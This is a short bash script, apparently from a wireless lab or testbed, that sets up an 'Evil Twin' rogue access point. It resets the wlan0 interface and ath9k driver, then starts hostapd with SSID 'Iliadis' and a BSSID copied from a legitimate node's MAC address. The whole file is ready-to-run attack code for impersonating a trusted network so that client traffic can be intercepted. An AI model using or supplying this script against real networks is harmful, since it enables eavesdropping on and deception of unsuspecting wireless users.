#!/bin/bash

echo "[*] Tearing down interfaces..."
killall hostapd wpa_supplicant 2>/dev/null
rfkill unblock all
ifconfig wlan0 down

echo "[*] Resetting kernel drivers..."
rmmod ath9k 2>/dev/null
modprobe ath9k
sleep 2

echo "[*] Bringing up Evil AP interface..."
ifconfig wlan0 192.168.1.1 up

# NOTE: Before running, you must manually replace MAC_ΤΟΥ_GOOD_AP with node084's real MAC!
echo -e "interface=wlan0\ndriver=nl80211\nssid=Iliadis\nhw_mode=g\nchannel=6\nbssid=MAC_ΤΟΥ_GOOD_AP" > hostapd_evil.conf
hostapd -B hostapd_evil.conf

echo "[+] Evil Twin AP is broadcasting."